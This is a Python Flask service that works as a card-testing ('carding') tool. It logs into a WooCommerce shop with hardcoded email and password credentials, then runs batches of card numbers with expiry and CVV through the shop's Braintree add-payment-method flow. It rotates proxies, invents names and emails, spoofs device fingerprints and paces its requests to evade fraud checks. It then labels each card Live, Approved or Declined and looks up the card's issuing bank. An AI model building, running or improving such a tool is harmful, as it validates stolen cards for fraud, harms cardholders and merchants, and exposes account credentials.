#!/usr/bin/env python3
"""
Braintree Auth Checker (Jobstars) — proxy-rotated minimal build
Endpoints:
  GET  /bt?cc=<card>[&proxy=<proxy>][&u=<name>]   -> plain text result
  GET  /health                                     -> {"ok": true, "proxies": N}
"""

import os
import re
import json
import base64
import time
import uuid
import random
import string
import threading
import itertools
import urllib3

import requests
from flask import Flask, request, Response

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# --------------------------------------------------------------------------
# Config
# --------------------------------------------------------------------------
SITE_DOMAIN = os.environ.get("SITE_DOMAIN", "https://jobstars.com").rstrip("/")
LOGIN_EMAIL = os.environ.get("LOGIN_EMAIL", "collinscotez92@gmail.com")
LOGIN_PASS  = os.environ.get("LOGIN_PASS",  "gOON@4321")
USERNAME    = os.environ.get("CHECKER_NAME", "Nyx")
UA = os.environ.get(
    "USER_AGENT",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "Chrome/120.0.0.0 Safari/537.36",
)
BIN_API = os.environ.get("BIN_API", "https://bins.antipublic.cc/bins/")
MAX_CARDS = int(os.environ.get("MAX_CARDS", "20"))
ADD_COOLDOWN = float(os.environ.get("ADD_COOLDOWN", "22"))
INTER_CARD_DELAY = float(os.environ.get("INTER_CARD_DELAY", "3"))
PROXY_TIMEOUT = float(os.environ.get("PROXY_TIMEOUT", "20"))

app = Flask(__name__)


# --------------------------------------------------------------------------
# Proxy pool
# --------------------------------------------------------------------------
def normalize_proxy(p):
    """Accept many proxy formats.

    user:pass@host:port           -> http://user:pass@host:port
    host:port:user:pass           -> http://user:pass@host:port
    host:port                     -> http://host:port
    http://... / socks5://...     -> unchanged
    """
    if not p:
        return None
    p = p.strip()
    if not p:
        return None

    if "://" in p:
        return p

    if "@" in p:
        return f"http://{p}"

    bits = p.split(":")
    if len(bits) == 2:
        return f"http://{bits[0]}:{bits[1]}"
    if len(bits) == 4:
        host, port, user, pw = bits
        return f"http://{user}:{pw}@{host}:{port}"

    return f"http://{p}"


def _load_proxies():
    """Accept PROXY / PROXIES env — comma or newline separated."""
    raw = os.environ.get("PROXIES") or os.environ.get("PROXY") or ""
    out = []
    for chunk in re.split(r"[\n,]+", raw):
        p = normalize_proxy(chunk)
        if p:
            out.append(p)
    return out


PROXIES = _load_proxies()
PROXY_CYCLE = itertools.cycle(PROXIES) if PROXIES else None
PROXY_LOCK = threading.Lock()

_add_lock = threading.Lock()


def next_proxy():
    if not PROXY_CYCLE:
        return None
    with PROXY_LOCK:
        return next(PROXY_CYCLE)


def resolve_proxy(request_proxy):
    """Per-request ?proxy= wins. Else env pool rotation. Else direct."""
    if request_proxy:
        return normalize_proxy(request_proxy)
    return next_proxy()


# --------------------------------------------------------------------------
# Helpers
# --------------------------------------------------------------------------
def generate_email():
    return f"user{''.join(random.choices(string.digits, k=6))}@gmail.com"


def generate_name():
    first = ["John", "James", "Robert", "Michael", "William", "David", "Richard", "Joseph"]
    last  = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller", "Davis"]
    return random.choice(first), random.choice(last)


def get_bin_info(bin_number):
    try:
        r = requests.get(f"{BIN_API}{bin_number}", timeout=10)
        d = r.json()
        return {
            "bank": d.get("bank", "Unknown"),
            "country": f"{d.get('country_name', 'Unknown')} - {d.get('country_flag', '')}",
            "type": f"{d.get('type', '')} {d.get('brand', '')}".strip(),
        }
    except Exception:
        return {"bank": "Unknown", "country": "Unknown - XX", "type": "Unknown"}


def find_nonce(html, name):
    m = re.search(rf'name="{re.escape(name)}"[^>]*value="([^"]+)"', html)
    if m:
        return m.group(1)
    m = re.search(rf'value="([^"]+)"[^>]*name="{re.escape(name)}"', html)
    return m.group(1) if m else None


def bt_b64_decode(raw):
    s = raw.replace("\\u0026", "&").replace("\\/", "/")
    s = re.sub(r"[^a-zA-Z0-9+/=_-].*$", "", s)
    s = s.replace("-", "+").replace("_", "/")
    pad = (-len(s)) % 4
    if pad == 3:
        return None
    if pad:
        s += "=" * pad
    return base64.b64decode(s)


def classify(raw):
    r = (raw or "").lower()

    if "risk_threshold" in r:
        return "Unknown", "Risk threshold rejected (proxy/IP flagged)", False
    if "so soon after" in r or "please wait" in r:
        return "Retry", "Cooldown — wait 20s", False
    if "gateway rejected" in r:
        return "Unknown", raw or "Gateway rejected", False
    if "cvv" in r and "required" in r:
        return "Unknown", "CVV required (not supplied)", False

    if "expired" in r:
        return "Declined", "Expired card", False
    if any(x in r for x in ["do not honor", "stolen", "fraud", "pickup",
                            "lost card", "restricted"]):
        return "Declined", raw or "Declined", False
    if "insufficient" in r or "funds" in r:
        return "Live", "Insufficient Funds", True
    if any(x in r for x in ["cvv", "cvc", "security code"]):
        return "Live", "2010: Issuer Declined CVV", True
    if "avs" in r:
        return "Live", "AVS Rejected / Live", True
    if "declined" in r or "processor" in r:
        return "Declined", raw or "Declined", False
    if "successfully added" in r:
        return "Approved", "1000: Approved", True

    return "Unknown", raw or "Unknown", False


def parse_cc_param(raw):
    if not raw:
        return []
    raw = raw.replace("\r", "")
    return [c.strip() for c in re.split(r"[\n,;]+", raw) if c.strip()]


def build_device_data():
    return json.dumps({
        "correlation_id": str(uuid.uuid4()),
        "device_session_id": uuid.uuid4().hex,
        "fraud_merchant_id": "600000",
        "is_risk_data_enabled": True,
        "credit_card": {"token": None, "bin": None},
        "device": {
            "browser": {
                "userAgent": UA,
                "platform": "Win32",
                "language": "en-US",
                "timeZone": "0",
                "screenWidth": 1920,
                "screenHeight": 1080,
                "colorDepth": 24,
                "isMobile": False,
            },
            "screen": {"width": 1920, "height": 1080, "colorDepth": 24},
            "mobile": None,
            "hardware": {"hardwareConcurrency": 8, "deviceMemory": 8},
        },
    }, separators=(",", ":"))


# --------------------------------------------------------------------------
# Core
# --------------------------------------------------------------------------
def check_card(cards, username=USERNAME, proxy=None):
    start = time.time()
    _px = {"http": proxy, "https": proxy} if proxy else None

    def fail(reason):
        return {
            "approved": False,
            "text": (
                f"Card: {cards}\n"
                f"Status: Failed\n"
                f"Response: {reason}\n"
                f"Gateway: Braintree Auth (Jobstars)\n"
                f"Proxy: {proxy or 'direct'}\n"
                f"Checked by: {username}\n"
                f"Time: {round(time.time() - start, 2)}s"
            ),
        }

    try:
        parts = cards.strip().replace("/", "|").split("|")
        if len(parts) < 4:
            return fail("Invalid format")

        cc  = parts[0].strip().replace(" ", "")
        mm  = parts[1].strip().replace(" ", "")
        yy  = parts[2].strip().replace(" ", "")
        cvv = parts[3].strip().replace(" ", "")

        if len(yy) == 4:
            yy = yy[-2:]
        mm = mm.zfill(2)
        yy = yy.zfill(2)

        if not (cc.isdigit() and mm.isdigit() and yy.isdigit() and cvv.isdigit()):
            return fail("Non-numeric values")

        if not LOGIN_EMAIL or not LOGIN_PASS:
            return fail("Missing LOGIN_EMAIL / LOGIN_PASS")

        session = requests.Session()
        session.verify = False
        session.headers.update({"User-Agent": UA})
        if proxy:
            session.proxies.update({"http": proxy, "https": proxy})

        # 1) login nonce
        resp = session.get(
            f"{SITE_DOMAIN}/my-account/",
            timeout=PROXY_TIMEOUT, proxies=_px,
        )
        login_nonce = find_nonce(resp.text, "woocommerce-login-nonce")
        if not login_nonce:
            return fail("No login nonce")

        # 2) login
        session.headers.update({"Content-Type": "application/x-www-form-urlencoded"})
        resp = session.post(
            f"{SITE_DOMAIN}/my-account/",
            data={
                "username": LOGIN_EMAIL,
                "password": LOGIN_PASS,
                "woocommerce-login-nonce": login_nonce,
                "_wp_http_referer": "/my-account/",
                "login": "Log in",
            },
            timeout=PROXY_TIMEOUT, allow_redirects=True, proxies=_px,
        )

        if "woocommerce-error" in resp.text:
            m = re.search(r"woocommerce-error[^>]*>(.*?)</(?:ul|div)>", resp.text, re.DOTALL)
            msg = re.sub(r"<[^>]+>", " ", m.group(1)).strip() if m else "Login rejected"
            msg = re.sub(r"\s+", " ", msg)
            return fail(f"Login failed: {msg[:80]}")

        # 3) payment page
        session.headers.pop("Content-Type", None)
        resp = session.get(
            f"{SITE_DOMAIN}/my-account/add-payment-method/",
            timeout=PROXY_TIMEOUT, proxies=_px,
        )
        html = resp.text

        # 4) braintree token
        encoded = re.search(r'eyJ2ZXJzaW9uIjoy[^"\']+', html)
        if not encoded:
            return fail("No Braintree token")

        bt_token = None
        try:
            raw_bytes = bt_b64_decode(encoded.group(0))
            if raw_bytes:
                data = json.loads(raw_bytes.decode("utf-8"))

                def walk(obj):
                    if isinstance(obj, dict):
                        if "authorizationFingerprint" in obj:
                            return obj["authorizationFingerprint"]
                        for v in obj.values():
                            r = walk(v)
                            if r:
                                return r
                    elif isinstance(obj, list):
                        for it in obj:
                            r = walk(it)
                            if r:
                                return r
                    return None

                bt_token = walk(data)
        except Exception:
            pass

        if not bt_token:
            return fail("No bt_token")

        # 5) payment nonce
        payment_nonce = find_nonce(html, "woocommerce-add-payment-method-nonce")
        if not payment_nonce:
            return fail("No payment nonce")

        # 6) tokenize through proxy too
        payload = {
            "clientSdkMetadata": {
                "source": "client",
                "integration": "custom",
                "sessionId": str(uuid.uuid4()),
            },
            "query": (
                "mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { "
                "tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } } }"
            ),
            "variables": {
                "input": {
                    "creditCard": {
                        "number": cc,
                        "expirationMonth": mm,
                        "expirationYear": f"20{yy}",
                        "cvv": cvv,
                    },
                    "options": {"validate": False},
                }
            },
            "operationName": "TokenizeCreditCard",
        }

        bt_resp = requests.post(
            "https://payments.braintree-api.com/graphql",
            json=payload,
            headers={
                "Authorization": f"Bearer {bt_token}",
                "Braintree-Version": "2018-05-10",
                "Content-Type": "application/json",
                "User-Agent": UA,
            },
            timeout=PROXY_TIMEOUT, verify=False, proxies=_px,
        )

        try:
            bt_json = bt_resp.json()
        except Exception:
            return fail(f"Braintree non-JSON (HTTP {bt_resp.status_code})")

        if bt_json.get("errors"):
            return fail(bt_json["errors"][0].get("message", "Tokenize error"))

        card_token = (bt_json.get("data") or {}).get("tokenizeCreditCard", {}).get("token")
        if not card_token:
            return fail("Tokenize failed")

        # 7) submit payment method
        first, last = generate_name()
        session.headers.update({"Content-Type": "application/x-www-form-urlencoded"})
        resp = session.post(
            f"{SITE_DOMAIN}/my-account/add-payment-method/",
            data={
                "payment_method": "braintree_cc",
                "braintree_cc_nonce_key": card_token,
                "braintree_cc_device_data": build_device_data(),
                "braintree_cc_3ds_nonce_key": "",
                "woocommerce-add-payment-method-nonce": payment_nonce,
                "_wp_http_referer": "/my-account/add-payment-method/",
                "woocommerce_add_payment_method": "1",
                "billing_first_name": first,
                "billing_last_name": last,
                "billing_email": generate_email(),
            },
            timeout=PROXY_TIMEOUT, allow_redirects=True, proxies=_px,
        )
        html = resp.text

        # 8) parse result
        notices = re.findall(
            r"<(?:div|ul)[^>]*woocommerce-(?:message|error|notice)[^>]*>(.*?)</(?:div|ul)>",
            html, re.DOTALL,
        )
        raw = ""
        for n in notices:
            clean = re.sub(r"<[^>]+>", " ", n)
            clean = re.sub(r"\s+", " ", clean).strip()
            if clean:
                raw = clean
                break

        if not raw:
            resp2 = session.get(
                f"{SITE_DOMAIN}/my-account/payment-methods/",
                timeout=PROXY_TIMEOUT, proxies=_px,
            )
            if "••••" in resp2.text or "&bull;&bull;&bull;&bull;" in resp2.text:
                raw = "Payment method successfully added"

        status, response_text, approved = classify(raw)
        took = round(time.time() - start, 2)

        if approved:
            info = get_bin_info(cc[:6])
            text = (
                f"Card: {cards}\n"
                f"Status: {status}\n"
                f"Response: {response_text}\n"
                f"Gateway: Braintree Auth (Jobstars)\n"
                f"Bank: {info['bank']}\n"
                f"Type: {info['type']}\n"
                f"Country: {info['country']}\n"
                f"Proxy: {proxy or 'direct'}\n"
                f"Checked by: {username}\n"
                f"Time: {took}s"
            )
        else:
            text = (
                f"Card: {cards}\n"
                f"Status: {status}\n"
                f"Response: {response_text}\n"
                f"Gateway: Braintree Auth (Jobstars)\n"
                f"Proxy: {proxy or 'direct'}\n"
                f"Checked by: {username}\n"
                f"Time: {took}s"
            )

        return {"approved": approved, "text": text}

    except requests.exceptions.ProxyError as e:
        return fail(f"Proxy error: {str(e)[:80]}")
    except requests.exceptions.Timeout:
        return fail("Proxy timeout")
    except Exception as e:
        return fail(str(e)[:120])


# --------------------------------------------------------------------------
# Routes
# --------------------------------------------------------------------------
def plain(text, code=200):
    return Response(text, status=code, mimetype="text/plain")


@app.route("/health", methods=["GET"])
def health():
    body = json.dumps({
        "ok": True,
        "proxies": len(PROXIES),
        "proxy_mode": "rotating" if PROXIES else "direct",
    })
    return Response(body, mimetype="application/json")


@app.route("/bt", methods=["GET", "POST"])
def bt():
    if request.method == "GET":
        raw_list = request.args.getlist("cc")
        raw = "\n".join(raw_list) if raw_list else ""
        username = request.args.get("u") or USERNAME
        req_proxy = request.args.get("proxy") or request.args.get("p")
    else:
        payload = request.get_json(silent=True) or request.form or {}
        raw = payload.get("cc") or ""
        if isinstance(raw, list):
            raw = "\n".join(raw)
        username = payload.get("u") or USERNAME
        req_proxy = payload.get("proxy") or payload.get("p")

    cards = parse_cc_param(raw)
    if not cards:
        return plain(
            "USAGE:\n"
            "  /bt?cc=4111111111111111|12|2026|123\n"
            "  /bt?cc=4111111111111111|12|2026|123&proxy=http://user:pass@host:port\n"
            "  /bt?cc=card1|MM|YY|CVV&cc=card2|MM|YY|CVV\n"
            "  /health\n"
            "\n"
            "PROXY FORMATS (all accepted):\n"
            "  user:pass@host:port\n"
            "  http://user:pass@host:port\n"
            "  socks5://user:pass@host:port\n"
            "  host:port\n"
            "  host:port:user:pass\n"
        )

    if len(cards) > MAX_CARDS:
        return plain(f"Too many cards ({len(cards)}). Max {MAX_CARDS}.", 400)

    out = []
    hit = 0
    last_add_ts = 0.0

    for idx, card in enumerate(cards):
        with _add_lock:
            if last_add_ts > 0:
                elapsed = time.time() - last_add_ts
                if elapsed < ADD_COOLDOWN:
                    time.sleep(ADD_COOLDOWN - elapsed)

            used_proxy = resolve_proxy(req_proxy)
            res = check_card(card, username, proxy=used_proxy)
            last_add_ts = time.time()

        out.append(res["text"])
        out.append("-" * 50)
        if res["approved"]:
            hit += 1

        if idx < len(cards) - 1:
            time.sleep(INTER_CARD_DELAY + random.uniform(0.5, 1.5))

    header = (
        f"Checked: {len(cards)} | Hits: {hit}\n"
        f"Proxy source: {'URL param' if req_proxy else ('env pool' if PROXIES else 'direct')}\n"
        f"{'=' * 50}\n\n"
    )
    return plain(header + "\n".join(out))


# --------------------------------------------------------------------------
if __name__ == "__main__":
    port = int(os.environ.get("PORT", "8080"))
    app.run(host="0.0.0.0", port=port, debug=False)
